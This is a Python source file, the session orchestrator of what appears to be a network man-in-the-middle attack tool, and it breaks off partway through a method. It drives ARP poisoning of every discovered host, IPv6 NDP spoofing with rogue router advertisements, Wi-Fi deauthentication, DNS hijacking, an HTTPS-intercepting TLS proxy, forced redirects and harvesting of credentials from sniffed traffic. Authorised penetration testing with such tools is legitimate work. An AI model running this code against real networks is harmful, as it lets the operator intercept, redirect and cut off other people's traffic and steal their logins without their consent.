"""Session orchestrator.

One object that owns every subsystem and the order they run in. The GUI talks
only to this class; nothing else needs to know that scapy exists.

Packet pipeline (capture thread):

    capture -> passive discovery -> forward -> poison confirm -> harvest -> dissect -> UI

Forwarding happens before dissection so a slow UI can never stall the victim's
traffic, and dissection is sampled when the rate is high, which keeps a busy
1 Gbps link from pinning a Python core.
"""

from __future__ import annotations

import html
import os
import subprocess
import threading
import time
from dataclasses import dataclass, field
from typing import Any, Callable, Iterable

from .. import util
from . import capture as cap_mod
from . import dissect as dissect_mod
from . import hosts as hosts_mod
from . import netinfo
from . import scanner
from . import tlsproxy
from . import webview
from . import wire
from . import ndp_poison
from . import wifi
from . import caplets
from .creds import CredHarvester
from .events import EventBus, K
from .forward import L2Forwarder
from .poison import ArpPoisoner


@dataclass
class SessionStats:
    started: float = field(default_factory=time.time)
    packets: int = 0
    bytes: int = 0
    forwarded: int = 0
    dropped: int = 0
    modified: int = 0
    creds: int = 0
    hosts: int = 0
    dns_hits: int = 0
    injected: int = 0
    web: int = 0


class Session:
    def __init__(self, bus: EventBus | None = None):
        self.bus = bus or EventBus()
        self.info: netinfo.IfaceInfo | None = None
        self.table = hosts_mod.HostTable(self.bus)
        self.sender = util.PacketSender()
        self.capture: cap_mod.CaptureEngine | None = None
        self.forwarder: L2Forwarder | None = None
        self.poisoner: ArpPoisoner | None = None
        self.ndp_spoofer: ndp_poison.NDPSpoofer | None = None
        self.wifi_deauther: wifi.WiFiDeauther | None = None
        self.wifi_monitor: wifi.WiFiMonitor | None = None
        self.channel_hopper: wifi.ChannelHopper | None = None
        self.caplets: caplets.CapletManager | None = caplets.CapletManager(self, self.bus)
        self.harvester = CredHarvester(self.bus)
        self.web = webview.WebObserver(self.bus)

        self.stats = SessionStats()
        self.proto_counts: dict[str, int] = {}
        self._packets: list[tuple[Any, int]] = []
        self._packets_lock = threading.Lock()
        self._pkt_index = 0
        self.max_packets = 40000

        self._dissect_budget = 0.0
        self._last_budget = time.time()
        self._dissect_out: set[int] = set()
        self._capture_thread_id: int | None = None
        self._stop = threading.Event()
        self._scan_thread: threading.Thread | None = None
        self.dissect_enabled = True
        self.sample_pps = 2500

        self.dns_log: list[dict[str, Any]] = []
        self.scan_results: dict[str, list[dict[str, Any]]] = {}
        self.redirect_url = ""
        self.iface_pref: str | None = None
        self.tls_proxy: tlsproxy.TLSProxy | None = None
        self.https_port = 443
        self.http_port = 80
        self._redirect_dns_owned = False
        self._redirect_dns_prev: str | None = None
        self._redirect_exempt = ""
        self._lock = threading.RLock()
        self._learn_cache: dict[str, float] = {}  # ip -> last learn ts
        self._our_mac_b: bytes = b"\x00" * 6
        self._auto_mode = True  # auto-select native vs scapy

    # ------------------------------------------------------------------ #
    # detection
    # ------------------------------------------------------------------ #
    def set_iface_pref(self, iface_key: str | None) -> None:
        """Pin (or clear) the adapter auto-detection should keep using."""
        self.iface_pref = (str(iface_key).strip() or None) if iface_key else None

    def autodetect(self, iface_key: str | None = None) -> netinfo.IfaceInfo | None:
        # Never leave an old poisoning loop running against a gateway we are
        # about to forget; restore those caches before the engines are rebuilt.
        if self.poisoner and self.poisoner.running:
            try:
                self.stop_mitm(restore=True)
            except Exception:
                pass
        if self.capture and self.capture.running:
            self.stop_capture()
        # The TLS proxy is steered by a DNS rule that points at the *old*
        # address, so it has to go before the interface is re-detected.
        was_https = bool(self.tls_proxy and self.tls_proxy.running)
        try:
            if was_https:
                self.stop_https_mitm()
        except Exception:
            pass
        old = self.info
        if self.forwarder is not None:
            try:
                self.forwarder.stop()
            except Exception:
                pass
        self.info = netinfo.detect(iface_key if iface_key is not None else self.iface_pref)
        if self.info is None:
            self.bus.alert("No interface", "No usable network interface with an IPv4 address was found.", "error")
            return None

        try:
            self._our_mac_b = wire.mac_to_bytes(self.info.mac)
        except Exception:
            self._our_mac_b = b"\x00" * 6

        self.sender.set_iface(self.info.key)
        self.table.clear()
        self.table.set_local(self.info.ips, self.info.gateway, cidr=self.info.cidr or "")
        if self.info.gateway and not self.info.gateway_mac:
            try:
                self.info.gateway_mac = netinfo.guess_gateway_mac(self.info) or ""
            except Exception:
                self.info.gateway_mac = ""

        self.table.upsert(self.info.ip, self.info.mac, vendor="This host")
        if self.info.gateway:
            self.table.upsert(self.info.gateway, self.info.gateway_mac)
            g = self.table.get(self.info.gateway)
            if g:
                g.is_gateway = True
        self.table.set_local(self.info.ips, self.info.gateway,
                             self.info.gateway_mac, cidr=self.info.cidr or "")

        self.capture = cap_mod.CaptureEngine(self.info.key, self.bus)
        self.capture.set_bpf(self._bpf())
        self.capture.set_callback(self._on_packet)
        self.capture.set_raw_callback(self._on_raw_frame)

        self.forwarder = L2Forwarder(
            iface_key=self.info.key,
            our_ip=self.info.ip,
            our_mac=self.info.mac,
            sender=self.sender,
            bus=self.bus,
            our_ips=list(self.info.ips),
            gateway_ip=self.info.gateway,
            gateway_mac=self.info.gateway_mac,
            cidr=self.info.cidr,
        )
        self.forwarder.set_dns_logger(self._on_dns)
        self.forwarder.prime_from_table(self.table)
        if self.redirect_url:
            # Follow the operator's URL across interface and Wi-Fi changes.
            self.forwarder.set_redirect(self.redirect_url)

        self.poisoner = ArpPoisoner(
            iface_key=self.info.key, our_ip=self.info.ip, our_mac=self.info.mac,
            sender=self.sender, bus=self.bus,
        )

        # NDP spoofer (IPv6 MITM)
        our_ip6 = util.ipv6_from(self.info.ips)
        router_ip6 = (getattr(self.info, "gateway_ipv6", "") or "").split("%", 1)[0]
        self.ndp_spoofer = ndp_poison.NDPSpoofer(
            iface_key=self.info.key,
            our_ip6=our_ip6,
            our_mac=self.info.mac,
            sender=self.sender,
            bus=self.bus,
            router_ip6=router_ip6,
            router_mac=self.info.gateway_mac if router_ip6 else "",
        )
        if our_ip6 and not router_ip6:
            # No IPv6 default gateway was advertised. Build a /64 from our
            # own global address and act as the router for that prefix.
            try:
                import ipaddress
                net = ipaddress.ip_network(our_ip6 + "/64", strict=False)
                self.ndp_spoofer.set_ra(str(net.network_address), 64, 10)
            except Exception:
                pass

        # Wi-Fi deauther (requires monitor mode capable adapter). Prefer the
        # native sender: injection has to bypass scapy to keep up with the
        # per-frame burst rate aireplay-ng uses.
        wifi_sender: Any = self.sender
        try:
            from .fastsend import NativeSender, available as fast_available
            if fast_available() and util.is_admin():
                native = NativeSender(self.info.key)
                if native.ok:
                    wifi_sender = native
        except Exception:
            pass
        self.wifi_deauther = wifi.WiFiDeauther(
            iface_key=self.info.key,
            sender=wifi_sender,
            bus=self.bus,
        )

        # Wi-Fi monitor
        self.wifi_monitor = wifi.WiFiMonitor(
            iface_key=self.info.key,
            bus=self.bus,
        )

        # Caplet manager (built once so loaded plugins survive a network change)
        if self.caplets is None:
            self.caplets = caplets.CapletManager(self, self.bus)

        self.bus.emit(K.STATE, {"running": False, "what": "interface"})
        self.bus.log(
            f"interface {self.info.name} ip={self.info.ip} mac={self.info.mac} "
            f"gw={self.info.gateway or '-'} cidr={self.info.cidr or '-'}",
            "info",
        )
        if old and old.key != self.info.key:
            self.bus.log(f"switched interface from {old.name} to {self.info.name}", "info")
        if was_https and self.redirect_url:
            # Follow the interface across network changes like the forwarder's
            # in-path redirect does.
            try:
                self.start_https_mitm(self.redirect_url)
            except Exception:
                pass
        return self.info

    def _bpf(self) -> str:
        """Capture filter.

        Our own transmissions are always excluded: a userspace MITM forwards
        frames with our source MAC, so capturing them again would double-count
        every forwarded packet in the UI and the loot views. ARP/NDP replies we
        forge carry our MAC too, so this also keeps our own poison out of the
        analysis pipeline.
        """
        base = "ip or arp or ip6"
        if self.info and self.info.mac:
            return f"({base}) and not ether src {self.info.mac}"
        return base

    # ------------------------------------------------------------------ #
    # capture
    # ------------------------------------------------------------------ #
    def start_capture(self, bpf: str | None = None) -> bool:
        if not self.capture:
            self.autodetect()
        if not self.capture:
            return False
        if bpf:
            self.capture.set_bpf(bpf)
        ok = self.capture.start()
        if ok:
            self._capture_thread_id = threading.get_ident()
        return ok

    def stop_capture(self) -> None:
        if self.capture:
            self.capture.stop()

    def restart_capture(self) -> bool:
        if self.capture:
            self.capture.stop()
            self.capture.set_bpf(self._bpf())
            return self.capture.start()
        return False

    def start_pcap(self, path: str) -> tuple[bool, str]:
        if not self.capture:
            self.autodetect()
        if not self.capture:
            return False, "no capture engine"
        return self.capture.start_pcap(path)

    def stop_pcap(self) -> str:
        return self.capture.stop_pcap() if self.capture else ""

    # ------------------------------------------------------------------ #
    # packet pipeline
    # ------------------------------------------------------------------ #
    def _on_packet(self, pkt: Any) -> None:
        """Scapy capture callback (used when the native engine is unavailable)."""
        self.stats.packets += 1
        try:
            self.stats.bytes += len(bytes(pkt))
        except Exception:
            pass
        self._process_packet(pkt, already_forwarded=False)

    def _process_packet(self, pkt: Any, *, already_forwarded: bool = False) -> None:
        """Shared pipeline for scapy packets from either capture mode."""
        # 1. passive discovery
        src_addr = ""
        try:
            from scapy.layers.inet import IP
            from scapy.layers.inet6 import IPv6
            if IP in pkt:
                src_addr = str(pkt[IP].src).split("%", 1)[0]
            elif IPv6 in pkt:
                src_addr = str(pkt[IPv6].src).split("%", 1)[0]
        except Exception:
            src_addr = ""
        existed = bool(src_addr) and self.table.get(src_addr) is not None
        try:
            hosts_mod.passive_learn(pkt, self.table)
        except Exception:
            pass
        if src_addr and not existed and self.caplets is not None:
            h = self.table.get(src_addr)
            if h is not None:
                try:
                    self.caplets.dispatch_host_new(h)
                except Exception:
                    pass

        # 1b. NDP confirmation / neighbour learning
        if self.ndp_spoofer is not None and self.ndp_spoofer.running:
            try:
                self.ndp_spoofer.on_packet(wire.parse(bytes(pkt)))
            except Exception:
                pass

        # 2. forwarding (before anything slow)
        if not already_forwarded and self.forwarder is not None:
            try:
                self.forwarder.handle(pkt)
            except Exception:
                pass

        # 3. poison confirmation
        if self.poisoner is not None:
            try:
                self.poisoner.on_packet(pkt)
            except Exception:
                pass

        # 4. credential harvesting
        try:
            new = self.harvester.feed(pkt)
            if new:
                self.stats.creds += len(new)
                if self.caplets is not None:
                    for cred in new:
                        self.caplets.dispatch_credential(cred)
        except Exception:
            pass

        # 5. web activity (HTTP URLs, TLS SNI, DNS names)
        try:
            if self.web.feed(pkt):
                self.stats.web = self.web.count()
        except Exception:
            pass

        # 6. extension hooks
        if self.caplets is not None:
            try:
                self.caplets.dispatch_packet(pkt)
            except Exception:
                pass

        # 7. dissect for the UI (sampled)
        self._dissect_and_emit(pkt)

    def _dissect_and_emit(self, pkt: Any) -> None:
        if not self.dissect_enabled or not self._allow_dissect():
            return
        try:
            info = dissect_mod.dissect(pkt, full=False)
        except Exception:
            return
        info["index"] = self._next_index(pkt)
        proto = str(info.get("proto") or "OTHER")
        self.proto_counts[proto] = self.proto_counts.get(proto, 0) + 1
        with self._packets_lock:
            self._packets.append((pkt, info["index"]))
            if len(self._packets) > self.max_packets:
                del self._packets[: len(self._packets) - self.max_packets]
        self.bus.emit(K.PACKET, info)

    # -- native raw path -------------------------------------------------- #
    def _on_raw_frame(self, raw: bytes, ts: float) -> None:
        """Native capture callback: parsed bytes, fast-forwarded when possible."""
        try:
            f = wire.parse(raw)
        except Exception:
            return
        if f is None:
            return

        # Never analyse a frame we transmitted ourselves. The capture filter
        # already drops these, but monitor-mode and fallback paths bypass it.
        if f.src_mac == self._our_mac_b:
            return

        self.stats.packets += 1
        self.stats.bytes += len(raw)

        # NDP confirmation must see every ICMPv6 ND frame, even if it is
        # otherwise eligible for the fast path. ND frames are always routed
        # through the scapy pipeline below (needs_scapy returns True), which
        # calls on_packet again — so only feed the fast-path frames here to
        # avoid sending duplicate neighbour advertisements.
        ndp_live = self.ndp_spoofer is not None and self.ndp_spoofer.running
        if ndp_live and f.l3 == "ipv6":
            is_nd = (f.proto == wire.IPPROTO_ICMPV6 and
                     f.icmp6_type in (wire.ICMPV6_NS, wire.ICMPV6_NA,
                                      wire.ICMPV6_RA, wire.ICMPV6_RS))
            if not is_nd:
                try:
                    self.ndp_spoofer.on_packet(f)
                except Exception:
                    pass

        redirect_active = bool(self.forwarder and self.forwarder.redirect_url)
        http_enabled = bool(self.forwarder and self.forwarder.http.enabled)
        dns_active = bool(self.forwarder and self.forwarder.dns.has_rules())
        heavy = wire.needs_scapy(f, redirect_active, http_enabled, dns_active)

        if not heavy:
            # Fast path: forward raw bytes, learn the sender, and only build a
            # scapy packet when the UI asks for a sampled dissection.
            if self.forwarder is not None:
                try:
                    self.forwarder.handle_raw(f)
                except Exception:
                    pass
            self._raw_learn(f)
            if self.dissect_enabled and self._allow_dissect():
                try:
                    from scapy.layers.l2 import Ether
                    self._dissect_and_emit(Ether(raw))
                except Exception:
                    pass
            return

        # Interesting frame: hand it to the full pipeline (may rewrite/forward).
        try:
            from scapy.layers.l2 import Ether
            pkt = Ether(raw)
        except Exception:
            return
        self._process_packet(pkt, already_forwarded=False)

    def _raw_learn(self, f: wire.Frame) -> None:
        """Update the host table from a parsed frame without scapy."""
        if f.l3 not in ("ipv4", "ipv6"):
            return
        src = f.src
        mac = f.src_mac_s
        if not src or not mac:
            return
        if f.l3 == "ipv6" and self.table.gateway_mac and mac == self.table.gateway_mac:
            # Remote IPv6 hosts arrive with the router's MAC; only the
            # router's own link-local address belongs in the LAN table.
            if self.table.get(src) is None and not src.lower().startswith("fe80"):
                return
        now = time.time()
        last = self._learn_cache.get(src)
        is_new = self.table.get(src) is None
        if last is not None and now - last < 5.0 and not is_new:
            return
        self._learn_cache[src] = now
        if len(self._learn_cache) > 8192:
            cutoff = now - 60.0
            self._learn_cache = {k: v for k, v in self._learn_cache.items() if v >= cutoff}
        try:
            self.table.upsert(src, mac)
            if self.info and src == self.info.gateway:
                h = self.table.get(src)
                if h:
                    h.is_gateway = True
            if self.info and src == getattr(self.info, "gateway_ipv6", ""):
                h = self.table.get(src)
                if h:
                    h.is_gateway = True
            if self.forwarder is not None and ":" in src:
                self.forwarder.prime_v6(src, mac)
            if is_new and self.caplets is not None:
                h = self.table.get(src)
                if h:
                    self.caplets.dispatch_host_new(h)
        except Exception:
            pass

    def _allow_dissect(self) -> bool:
        now = time.time()
        if now - self._last_budget >= 1.0:
            self._last_budget = now
            pps = self.capture.rate.rate_pps if self.capture else 0
            if pps > self.sample_pps:
                self._dissect_budget = self.sample_pps
                if self.bus and int(now) % 10 == 0:
                    self.bus.log(f"high rate ({pps:.0f} pps): dissection sampled at "
                                 f"{self.sample_pps}/s, forwarding unaffected", "info")
            else:
                self._dissect_budget = float("inf")
        if self._dissect_budget == float("inf"):
            return True
        if self._dissect_budget <= 0:
            return False
        self._dissect_budget -= 1
        return True

    def _next_index(self, pkt: Any) -> int:
        with self._packets_lock:
            self._pkt_index += 1
            idx = self._pkt_index
            # stash for inspect() lookups
            self._dissect_out.add(idx)
            if len(self._dissect_out) > self.max_packets * 2:
                self._dissect_out = set(sorted(self._dissect_out)[-self.max_packets:])
        return idx

    def inspect_packet(self, index: int) -> dict[str, Any] | None:
        with self._packets_lock:
            for pkt, idx in reversed(self._packets):
                if idx == index:
                    try:
                        return dissect_mod.dissect(pkt, index=index, full=True)
                    except Exception:
                        return None
        return None

    def packets_snapshot(self) -> list[tuple[Any, int]]:
        with self._packets_lock:
            return list(self._packets)

    def clear_packets(self) -> None:
        with self._packets_lock:
            self._packets.clear()

    # ------------------------------------------------------------------ #
    # discovery
    # ------------------------------------------------------------------ #
    def scan_hosts(self, resolve: bool = True) -> None:
        if not self.info:
            self.autodetect()
        if not self.info or not self.info.cidr:
            self.bus.alert("Discovery", "No subnet detected; cannot ARP sweep.", "warn")
            return
        if self._scan_thread and self._scan_thread.is_alive():
            self.bus.log("host discovery already running", "warn")
            return

        def work() -> None:
            self.bus.log(f"ARP sweep on {self.info.cidr} ...", "info")
            hosts_mod.arp_sweep(self.info.key, self.info.cidr, self.bus, self.table)
            self.stats.hosts = self.table.count()
            self.bus.emit(K.STATE, {"running": False, "what": "discovery"})
            # Shared/hostel Wi-Fi commonly enables AP isolation: the gateway
            # answers ARP but peers never do. Tell the operator why MITM will
            # not see victims instead of silently showing an empty host list.
            others = [h for h in self.table.all()
                      if not h.is_self and not h.is_gateway]
            if not others:
                self.bus.alert(
                    "No peers visible",
                    "Only the gateway answered. This network is probably using "
                    "AP/client isolation (common on hostel, hotel and guest Wi-Fi), "
                    "so L2 MITM cannot see other devices. You can still monitor "
                    "your own traffic, and Wi-Fi deauth works if your adapter "
                    "supports monitor mode + injection.",
                    "warn",
                )
            if resolve:
                hosts_mod.resolve_hostnames(self.table, self.bus)
            self.bus.log(f"discovery finished: {self.table.count()} hosts", "info")

        self.bus.emit(K.STATE, {"running": True, "what": "discovery"})
        self._scan_thread = threading.Thread(target=work, name="discovery", daemon=True)
        self._scan_thread.start()

    def refresh_gateway(self) -> str:
        if not self.info:
            return ""
        mac = netinfo.mac_for_ip(self.info.gateway, self.info.key) if self.info.gateway else None
        if mac:
            self.info.gateway_mac = mac
            self.table.upsert(self.info.gateway, mac)
            if self.forwarder:
                self.forwarder.gateway_mac = util.mac_norm(mac)
                self.forwarder.prime_mac(self.info.gateway, mac)
        return mac or ""

    # ------------------------------------------------------------------ #
    # MITM
    # ------------------------------------------------------------------ #
    def start_mitm(self, target_ips: list[str] | None = None, *,
                   fullduplex: bool = True, oneway: bool = False,
                   ban: bool = False, interval: float = 1.2,
                   include_gateway_as_target: bool = False) -> tuple[bool, str]:
        if not self.info:
            self.autodetect()
        if not self.info or not self.poisoner or not self.forwarder:
            return False, "no interface configured"
        if not self.info.gateway:
            return False, "no gateway detected - is this interface actually routed?"
        if not self.info.gateway_mac:
            self.refresh_gateway()
        if not self.info.gateway_mac:
            return False, "gateway MAC unknown - ARP for the gateway failed"

        gw = self.info.gateway
        gw_mac = self.info.gateway_mac

        # targets
        if target_ips:
            pairs = []
            for ip in target_ips:
                h = self.table.get(ip)
                if h and h.mac:
                    pairs.append((ip, h.mac))
                elif ip == gw:
                    pairs.append((ip, gw_mac))
            if not pairs:
                return False, "none of the selected targets have a known MAC"
        else:
            pairs = [(h.ip, h.mac) for h in self.table.all()
                     if h.mac and not h.is_self and h.ip != gw
                     and h.mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff")]
            if include_gateway_as_target:
                pairs.append((gw, gw_mac))
            if not pairs:
                return False, "no victims - run discovery first"

        spoofed = [(gw, gw_mac)]
        # ARP is IPv4-only; IPv6 victims belong to the NDP path.
        pairs = [(ip, mac) for ip, mac in pairs if util.is_valid_ipv4(ip)]
        # never poison ourselves or the gateway's own entry against itself
        pairs = [(ip, mac) for ip, mac in pairs if ip != self.info.ip]
        if not pairs:
            return False, "no IPv4 victims selected (use IPv6 NDP for IPv6 hosts)"

        self.poisoner.interval = interval
        self.poisoner.fullduplex = fullduplex and not oneway
        self.poisoner.oneway = oneway
        self.poisoner.ban = ban
        self.poisoner.set_targets(pairs)
        self.poisoner.set_spoofed(spoofed)

        self.forwarder.enabled = not ban
        self.forwarder.gateway_mac = gw_mac
        self.forwarder.gateway_ip = gw
        self.forwarder.cidr = self.info.cidr
        self.forwarder.prime_mac(gw, gw_mac)
        self.forwarder.prime_from_table(self.table)

        # forwarding needs the sniffer running
        if not (self.capture and self.capture.running):
            if self.capture is None:
                return False, "no capture engine"
            self.capture.set_bpf(self._bpf())
            if not self.capture.start():
                return False, "capture failed to start; forwarding would drop traffic"

        if not self.poisoner.start():
            return False, "poisoner failed to start"

        mode = "ban (blackhole)" if ban else ("full-duplex" if fullduplex and not oneway else "one-way")
        self.bus.log(f"MITM active: {len(pairs)} victim(s) -> {gw}, mode={mode}, "
                     f"forwarding={'off' if ban else 'userspace'}", "warn")
        self.bus.emit(K.STATE, {"running": True, "what": "mitm"})
        return True, f"poisoning {len(pairs)} victims"

    def stop_mitm(self, restore: bool = True) -> None:
        if self.poisoner:
            self.poisoner.stop(restore=restore)
        if self.forwarder:
            self.forwarder.enabled = False
        self.bus.emit(K.STATE, {"running": False, "what": "mitm"})
        self.bus.log("MITM stopped", "info")

    # ------------------------------------------------------------------ #
    # IPv6 NDP MITM
    # ------------------------------------------------------------------ #
    def start_ndp(self, target_ips: list[str] | None = None, *,
                  fullduplex: bool = True, interval: float = 1.0,
                  router_ip6: str | None = None, ra_prefix: str | None = None,
                  prefix_len: int = 64) -> tuple[bool, str]:
        if not self.info:
            self.autodetect()
        if not self.info or not self.ndp_spoofer or not self.forwarder:
            return False, "no interface configured"
        our6 = util.ipv6_from(self.info.ips)
        if not our6:
            return False, "this interface has no IPv6 address"
        self.ndp_spoofer.our_ip6 = our6
        self.ndp_spoofer.interval = max(0.2, interval)
        self.ndp_spoofer.fullduplex = fullduplex

        if router_ip6 is not None:
            if router_ip6 and not self.ndp_spoofer.set_router(router_ip6, self.info.gateway_mac):
                return False, f"invalid IPv6 router address: {router_ip6}"
        if ra_prefix is not None:
            if ra_prefix and not self.ndp_spoofer.set_ra(ra_prefix, prefix_len, 10):
                return False, f"invalid IPv6 prefix: {ra_prefix}"

        targets: list[tuple[str, str]] = []
        if target_ips:
            for ip in target_ips:
                h = self.table.get(ip)
                if h and h.mac and util.is_valid_ipv6(ip):
                    targets.append((ip, h.mac))
            if not targets:
                return False, "none of the selected targets are IPv6 hosts with a known MAC"
        else:
            own = set(self.info.ips)
            for h in self.table.all():
                if h.mac and util.is_valid_ipv6(h.ip) and h.ip not in own:
                    targets.append((h.ip, h.mac))
        if targets:
            self.ndp_spoofer.set_targets(targets)
        else:
            # No IPv6 neighbours learned yet: clear any stale victims so the
            # spoofer does not keep advertising for hosts from a previous run.
            self.ndp_spoofer.set_targets([])

        if not (self.capture and self.capture.running):
            if self.capture is None:
                return False, "no capture engine"
            self.capture.set_bpf(self._bpf())
            if not self.capture.start():
                return False, "capture failed to start; forwarding would drop traffic"
        self.forwarder.enabled = True

        if not self.ndp_spoofer.start():
            return False, "NDP spoofer failed to start"
        self.bus.log(
            f"IPv6 NDP MITM active: {len(targets)} victim(s), "
            f"router={self.ndp_spoofer.router_ip6 or '-'}, "
            f"RA={'on' if self.ndp_spoofer.ra_prefix else 'off'}",
            "warn",
        )
        self.bus.emit(K.STATE, {"running": True, "what": "ndp"})
        return True, f"NDP spoofing {len(targets)} IPv6 victim(s)"

    def stop_ndp(self) -> None:
        if self.ndp_spoofer:
            self.ndp_spoofer.stop()
        if self.forwarder and not (self.poisoner and self.poisoner.running):
            self.forwarder.enabled = False
        self.bus.emit(K.STATE, {"running": False, "what": "ndp"})

    # ------------------------------------------------------------------ #
    # Wi-Fi
    # ------------------------------------------------------------------ #
    def start_wifi_deauth(self, client_macs: list[str], bssid: str,
                          reason: int = 7, interval: float = 0.1,
                          broadcast: bool = True) -> tuple[bool, str]:
        if not self.wifi_deauther:
            return False, "Wi-Fi subsystem not initialised"
        if not util.is_admin():
            return False, "Wi-Fi injection requires Administrator"
        self.wifi_deauther.clear_targets()
        for mac in client_macs:
            self.wifi_deauther.add_target(mac, bssid, reason)
        if not self.wifi_deauther.targets:
            return False, "no valid client MACs"
        self.wifi_deauther.broadcast = broadcast
        self.wifi_deauther.interval = max(0.02, interval)
        if not self.wifi_deauther.start():
            return False, "deauther failed to start (adapter may not support injection)"
        return True, f"deauthing {len(self.wifi_deauther.targets)} client(s) on {bssid}"

    def stop_wifi_deauth(self) -> None:
        if self.wifi_deauther:
            self.wifi_deauther.stop()

    def start_wifi_monitor(self, on_frame: Callable[[bytes, float], None] | None = None) -> tuple[bool, str]:
        if not self.wifi_monitor:
            return False, "Wi-Fi monitor not initialised"
        if on_frame:
            self.wifi_monitor.set_callback(on_frame)
        if not self.wifi_monitor.start():
            return False, "monitor mode failed (adapter must support it)"
        return True, f"monitor capture on {self.info.key if self.info else '?'}"

    def stop_wifi_monitor(self) -> None:
        if self.wifi_monitor:
            self.wifi_monitor.stop()

    # ------------------------------------------------------------------ #
    # rules
    # ------------------------------------------------------------------ #
    def set_dns_rules(self, mapping: dict[str, str], mode: str = "hijack") -> int:
        if not self.forwarder:
            return 0
        self.forwarder.dns.clear()
        self.forwarder.dns.mode = mode
        n = 0
        for host, ip in mapping.items():
            if self.forwarder.dns.add(host, ip):
                n += 1
        # Loading a rule set replaces the whole table; an armed HTTPS redirect
        # still needs its catch-all (and target exemption) to keep working.
        self._reassert_redirect_dns()
        self.bus.log(f"DNS rules loaded: {n} entr{'y' if n == 1 else 'ies'} (mode={mode})", "info")
        self.bus.emit(K.RULE, {"dns": self.forwarder.dns.snapshot()})
        return n

    def add_dns_rule(self, host: str, ip: str) -> bool:
        if not self.forwarder:
            return False
        ok = self.forwarder.dns.add(host, ip)
        if ok:
            self.bus.emit(K.RULE, {"dns": self.forwarder.dns.snapshot()})
            self.bus.log(f"DNS rule: {host} -> {ip}", "info")
        return ok

    def remove_dns_rule(self, host: str) -> None:
        if self.forwarder:
            self.forwarder.dns.remove(host)
            self.bus.emit(K.RULE, {"dns": self.forwarder.dns.snapshot()})

    def clear_dns_rules(self) -> None:
        if self.forwarder:
            self.forwarder.dns.clear()
            self._reassert_redirect_dns()
            self.bus.emit(K.RULE, {"dns": self.forwarder.dns.snapshot()})

    # -- redirect --------------------------------------------------------- #
    def set_redirect(self, url: str) -> tuple[bool, str]:
        """Push every device's next page view to ``url`` (blank clears it).

        Clearing stops the HTTPS proxy and removes the catch-all DNS rule.
        Arming starts both: cleartext redirects happen in-path, HTTPS ones in
        the TLS proxy that the hijacked DNS points at us.
        """
        if not self.forwarder:
            self.autodetect()
        if not self.forwarder:
            return False, "no interface configured"
        ok, msg = self.forwarder.set_redirect(url)
        if not ok:
            return ok, msg
        self.redirect_url = self.forwarder.redirect_url
        if not self.redirect_url:
            self.stop_https_mitm()
            self.bus.log(msg, "info")
            self.bus.emit(K.RULE, {"redirect": self.forwarder.redirect_summary()})
            return True, msg

        hok, hmsg = self.start_https_mitm(self.redirect_url)
        self.bus.log(msg + (" · HTTPS MITM on" if hok else f" · HTTPS MITM off: {hmsg}"),
                     "warn")
        self.bus.emit(K.RULE, {"redirect": self.forwarder.redirect_summary()})
        if hok:
            return True, f"{msg} (HTTPS intercepted too - clients see a cert warning)"
        return True, f"{msg} (HTTPS not intercepted: {hmsg})"

    def start_https_mitm(self, url: str | None = None) -> tuple[bool, str]:
        """Intercept HTTPS: TLS proxy on :443 plus a catch-all DNS answer.

        The victim's DNS is pointed at us so its TCP/443 lands on the proxy;
        the redirect target is exempted so the browser can load the page it is
        sent to. Requires the ``cryptography`` package for the local CA.
        """
        if not self.forwarder:
            self.autodetect()
        if not self.info or not self.forwarder:
            return False, "no interface configured"
        if not tlsproxy.HAVE_CRYPTOGRAPHY:
            return False, "install the 'cryptography' package (pip install cryptography)"
        url = (url if url is not None else self.redirect_url or "").strip()
        if url:
            # `https on URL` arms the cleartext redirect too, so one URL covers
            # HTTP and HTTPS together.
            uok, umsg = self.forwarder.set_redirect(url)
            if not uok:
                return False, umsg
            self.redirect_url = self.forwarder.redirect_url
            url = self.redirect_url
        elif not self.forwarder.redirect_url:
            self.redirect_url = ""
        if self.tls_proxy is None:
            self.tls_proxy = tlsproxy.TLSProxy(
                self.bus, redirect_url=url, our_ip=self.info.ip,
                http_port=self.http_port, https_port=self.https_port,
                on_request=self._on_https_request,
            )
        else:
            self.tls_proxy.redirect_url = url
        ok, msg = self.tls_proxy.start(https_port=self.https_port,
                                       http_port=self.http_port)
        if not ok:
            self.bus.log(f"HTTPS MITM failed: {msg}", "error")
            return False, msg

        self.redirect_url = url
        self._takeover_redirect_dns()
        dns = self.forwarder.dns
        self.bus.emit(K.RULE, {"dns": dns.snapshot()})
        self.bus.emit(K.STATE, {"running": True, "what": "https"})
        return True, msg

    def _redirect_target_host(self) -> str:
        url = (self.redirect_url or "").strip()
        if not url:
            return ""
        try:
            from urllib.parse import urlsplit
            return (urlsplit(url).hostname or "").lower().rstrip(".")
        except Exception:
            return ""

    def _takeover_redirect_dns(self) -> None:
        """Point the catch-all DNS rule at us and exempt the redirect target.

        Remembers what ``*`` mapped to before so stopping restores the
        operator's own rule instead of deleting it.
        """
        if not (self.forwarder and self.info):
            return
        dns = self.forwarder.dns
        target_host = self._redirect_target_host()
        if self._redirect_exempt and self._redirect_exempt != target_host:
            dns.unexempt(self._redirect_exempt)
        if target_host:
            dns.exempt(target_host)
        self._redirect_exempt = target_host

        current = dns.snapshot().get("*")
        if self._redirect_dns_owned:
            # Re-arming with a new URL: keep ownership and our previous value.
            if current != self.info.ip:
                dns.add("*", self.info.ip)
        elif current == self.info.ip:
            # Already catch-all to us (e.g. operator rule): leave it and do
            # not remove it on stop.
            self._redirect_dns_owned = False
            self._redirect_dns_prev = None
        else:
            self._redirect_dns_prev = current
            dns.add("*", self.info.ip)
            self._redirect_dns_owned = True
        dns.enabled = True

    def _reassert_redirect_dns(self) -> None:
        """Keep the catch-all and exemption after a rule-table reload/clear."""
        if not (self.forwarder and self.info and self.tls_proxy and self.tls_proxy.running):
            return
        dns = self.forwarder.dns
        if dns.snapshot().get("*") != self.info.ip:
            if not self._redirect_dns_owned:
                self._redirect_dns_prev = dns.snapshot().get("*")
            dns.add("*", self.info.ip)
            self._redirect_dns_owned = True
        target_host = self._redirect_target_host()
        if target_host:
            dns.exempt(target_host)
            self._redirect_exempt = target_host
        dns.enabled = True

    def stop_https_mitm(self) -> None:
        changed = False
        if self.tls_proxy and self.tls_proxy.running:
            self.tls_proxy.stop()
            changed = True
        dns = self.forwarder.dns if self.forwarder else None
        if dns is not None:
            if self._redirect_dns_owned:
                ours = self.info.ip if self.info else ""
                if ours and dns.snapshot().get("*") == ours:
                    if self._redirect_dns_prev:
                        dns.add("*", self._redirect_dns_prev)
                    else:
                        dns.remove("*")
                self._redirect_dns_owned = False
                self._redirect_dns_prev = None
            if self._redirect_exempt:
